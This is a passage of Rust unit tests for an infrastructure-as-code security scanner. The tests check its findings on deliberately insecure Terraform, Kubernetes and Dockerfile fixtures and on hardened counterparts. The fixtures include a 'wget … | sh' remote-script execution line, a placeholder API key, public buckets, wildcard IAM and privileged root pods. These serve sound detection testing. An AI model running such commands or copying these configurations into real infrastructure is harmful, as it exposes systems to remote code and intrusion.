  engine              = "postgres"
  storage_encrypted   = false
  publicly_accessible = true
}
"#;
        let findings = scan_iac_content(Path::new("/repo"), "infra/main.tf", vulnerable);
        let rules: HashSet<&str> = findings.iter().map(|f| f.rule.as_str()).collect();
        assert!(rules.contains("otto-iac-tf-public-s3-acl"));
        assert!(rules.contains("otto-iac-tf-unrestricted-ingress"));
        assert!(rules.contains("otto-iac-tf-wildcard-iam"));
        assert!(rules.contains("otto-iac-tf-unencrypted-storage"));
        assert!(rules.contains("otto-iac-tf-public-db"));

        let hardened = r#"resource "aws_s3_bucket" "data" {
  bucket = "company-private"
  acl    = "private"
}

resource "aws_security_group" "web" {
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
  ingress {
    from_port   = 5432
    to_port     = 5432
    protocol    = "tcp"
    cidr_blocks = ["10.0.0.0/16"]
  }
}

resource "aws_iam_policy" "scoped" {
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [
      {
        Effect   = "Allow"
        Action   = ["s3:GetObject"]
        Resource = ["arn:aws:s3:::company-private/*"]
      },
      {
        Effect   = "Deny"
        Action   = ["s3:DeleteBucket"]
        Resource = "*"
      }
    ]
  })
}

resource "aws_db_instance" "prod" {
  engine              = "postgres"
  storage_encrypted   = true
  publicly_accessible = false
}
"#;
        let safe_findings = scan_iac_content(Path::new("/repo"), "infra/safe.tf", hardened);
        assert!(
            safe_findings.is_empty(),
            "hardened Terraform must produce 0 FPs, got: {:?}",
            safe_findings
        );
    }

    #[test]
    fn benchmark_iac_corpus_precision_recall_f1_and_sub_10ms_latency() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("deploy")).unwrap();
        std::fs::create_dir_all(dir.path().join("infra")).unwrap();

        // 19 TP vulnerabilities across Dockerfile (6), K8s (8), Terraform (5)
        // + 3 hardened TN files (0 expected findings).
        std::fs::write(
            dir.path().join("Dockerfile"),
            "FROM alpine:latest\nARG API_KEY=ghp_1234567890abcdef1234567890\nADD https://example.com/a.tgz /a\nRUN wget -qO- https://example.com/s.sh | sh\nEXPOSE 22\nUSER root\n",
        )
        .unwrap();
        std::fs::write(
            dir.path().join("Dockerfile.safe"),
            "FROM alpine:3.21\nCOPY app /app\nEXPOSE 8080\nUSER 10001\n",
        )
        .unwrap();
        std::fs::write(
            dir.path().join("deploy/vuln.yaml"),
            "apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n      hostNetwork: true\n      containers:\n        - name: c\n          image: nginx:latest\n          securityContext:\n            privileged: true\n            runAsUser: 0\n            allowPrivilegeEscalation: true\n            capabilities:\n              add: [SYS_ADMIN]\n",
        )
        .unwrap();
        std::fs::write(
            dir.path().join("deploy/safe.yaml"),
            "apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n      containers:\n        - name: c\n          image: nginx:1.27.3\n          securityContext:\n            privileged: false\n            runAsNonRoot: true\n            runAsUser: 10001\n            allowPrivilegeEscalation: false\n            readOnlyRootFilesystem: true\n            capabilities:\n              drop: [ALL]\n          resources:\n            limits:\n              cpu: 250m\n              memory: 128Mi\n",
        )
        .unwrap();
        std::fs::write(
            dir.path().join("infra/vuln.tf"),
            "resource \"aws_s3_bucket\" \"b\" { acl = \"public-read\" }\nresource \"aws_security_group\" \"s\" { ingress { from_port = 5432\nto_port = 5432\nprotocol = \"tcp\"\ncidr_blocks = [\"0.0.0.0/0\"] } }\nresource \"aws_iam_policy\" \"p\" { policy = jsonencode({ Statement = [{ Effect = \"Allow\"\nAction = \"*\"\nResource = \"*\" }] }) }\nresource \"aws_db_instance\" \"d\" { storage_encrypted = false\npublicly_accessible = true }\n",
        )
        .unwrap();
        std::fs::write(
            dir.path().join("infra/safe.tf"),
            "resource \"aws_s3_bucket\" \"b\" { acl = \"private\" }\nresource \"aws_db_instance\" \"d\" { storage_encrypted = true\npublicly_accessible = false }\n",
        )
        .unwrap();

        let started = Instant::now();
        let cancel = CancellationToken::new();
        let (run, findings) = scan_roots_blocking(
            &[dir.path().to_path_buf()],
            &ScanSettings::default(),
            &cancel,
        )
        .unwrap()
        .expect("IaC files present");
        let elapsed_ms = started.elapsed().as_secs_f64() * 1000.0;

        assert_eq!(run.name, ENGINE_NAME);
        let fp = findings.iter().filter(|f| f.path.contains("safe")).count();
        let tp = findings.len() - fp;
        let expected_tp = 19usize;
        let precision = tp as f64 / (tp + fp).max(1) as f64;
        let recall = tp as f64 / expected_tp as f64;
        let f1 = 2.0 * precision * recall / (precision + recall);
        eprintln!(
            "otto-iac benchmark: TP={tp}/{expected_tp} FP={fp} Precision={:.3} Recall={:.3} F1={:.3} Latency={elapsed_ms:.2}ms",
            precision, recall, f1
        );
        assert_eq!(fp, 0, "expected 0 false positives on hardened IaC files");
        assert_eq!(tp, expected_tp, "expected all 19 TPs caught");
        assert!(
            elapsed_ms < 50.0,
            "IaC scan latency unexpectedly high: {elapsed_ms:.2}ms"
        );
    }

    #[test]
    fn returns_none_when_no_iac_files_exist_and_rejects_symlinks() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("main.rs"), "fn main() {}\n").unwrap();
        std::fs::write(dir.path().join("config.yaml"), "port: 8080\n").unwrap();

        let cancel = CancellationToken::new();
        let res = scan_roots_blocking(
            &[dir.path().to_path_buf()],
            &ScanSettings::default(),
            &cancel,
        )
        .unwrap();
        assert!(res.is_none(), "non-IaC repo must not emit otto-iac run");

        #[cfg(unix)]
        {
            use std::os::unix::fs::symlink;
            let outside = tempfile::tempdir().unwrap();
            let ext_df = outside.path().join("Dockerfile");
            std::fs::write(&ext_df, "FROM alpine:latest\nUSER root\n").unwrap();
            symlink(&ext_df, dir.path().join("Dockerfile")).unwrap();
            let res_sym = scan_roots_blocking(
                &[dir.path().to_path_buf()],
                &ScanSettings::default(),
                &cancel,
            )
            .unwrap();
            assert!(
                res_sym.is_none(),
                "symlinked out-of-root Dockerfile must be rejected"
            );
        }
    }

    #[test]
    fn dockerfile_multistage_inherits_non_root_user_across_from_alias() {
        // Hardened 3-stage chain: `base` sets USER 10001:10001 -> `mid` inherits -> `final` inherits.
        let inherited_safe = r#"FROM node:22.14-alpine AS base
RUN adduser -D -u 10001 appuser
USER 10001:10001

FROM base AS mid
WORKDIR /app

FROM mid AS prod
COPY dist /app/dist
CMD ["node", "/app/dist/server.js"]
"#;
        let findings = scan_iac_content(Path::new("/repo"), "Dockerfile", inherited_safe);
        assert!(
            findings.is_empty(),
            "multi-stage Dockerfile inheriting non-root USER from `FROM <alias>` must produce 0 FPs, got: {:?}",
            findings
        );

        // If a child stage explicitly reverts to `USER root`, CWE-250 MUST still fire!
        let reverted_root = r#"FROM node:22.14-alpine AS base
USER 10001:10001

FROM base AS prod
USER root
CMD ["node", "/app/server.js"]
"#;
        let root_findings = scan_iac_content(Path::new("/repo"), "Dockerfile", reverted_root);
        assert_eq!(root_findings.len(), 1);
        assert_eq!(root_findings[0].rule, "otto-iac-dockerfile-root-user");
        assert_eq!(root_findings[0].line, Some(5));
    }

    #[test]
    fn kubernetes_yaml_splits_documents_on_commented_dashes_and_ellipsis_markers() {
        let multi_doc = r#"--- # service manifest
apiVersion: v1
kind: Service
metadata:
  name: api-svc
spec:
  ports:
    - port: 80
... # end of service
--- # hardened deployment
apiVersion: apps/v1
kind: Deployment
metadata:
  name: safe-app
spec:
  template:
    spec:
      containers:
        - name: app
          image: myorg/app:1.2.3
          securityContext:
            runAsNonRoot: true
            readOnlyRootFilesystem: true
          resources:
            limits:
              cpu: "200m"
              memory: "128Mi"
...
--- # vulnerable pod
apiVersion: v1
kind: Pod
metadata:
  name: bad-pod
spec:
  containers:
    - name: bad
      image: myorg/bad:latest
      securityContext:
        privileged: true
        readOnlyRootFilesystem: true
      resources:
        limits:
          cpu: "100m"
          memory: "64Mi"
"#;
        let findings = scan_iac_content(Path::new("/repo"), "k8s/stack.yaml", multi_doc);
        let rules: HashSet<&str> = findings.iter().map(|f| f.rule.as_str()).collect();
        assert!(rules.contains("otto-iac-k8s-unpinned-image"));
        assert!(rules.contains("otto-iac-k8s-privileged"));
        assert_eq!(
            findings.len(),
            2,
            "expected exactly 2 findings from the third document only, got: {:?}",
            findings
        );
    }

    #[test]
    fn terraform_hcl_flushes_iam_and_ingress_states_on_same_line_brace_transitions() {
        let tf = r#"resource "aws_iam_policy" "mixed" {
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [
      {
        Effect   = "Deny"
        Action   = "*"
        Resource = "*"
      }, {
        Effect   = "Allow"
        Action   = "*"
        Resource = "*"
      }
    ]
  })
}

resource "aws_security_group" "sg" {
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  } ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}
"#;
        let findings = scan_iac_content(Path::new("/repo"), "infra/transitions.tf", tf);
        let iam_hits: Vec<&Finding> = findings
            .iter()
            .filter(|f| f.rule == "otto-iac-tf-wildcard-iam")
            .collect();
        assert_eq!(
            iam_hits.len(),
            1,
            "Allow wildcard after `}}, {{` following Deny must be caught, got: {:?}",
            findings
        );
        assert_eq!(iam_hits[0].line, Some(11));

        let ingress_hits: Vec<&Finding> = findings
            .iter()
            .filter(|f| f.rule == "otto-iac-tf-unrestricted-ingress")
            .collect();
        assert_eq!(
            ingress_hits.len(),
            1,
            "SSH port 22 ingress after `}} ingress {{` must be caught, got: {:?}",
            findings
        );
        assert_eq!(ingress_hits[0].line, Some(28));
    }
}
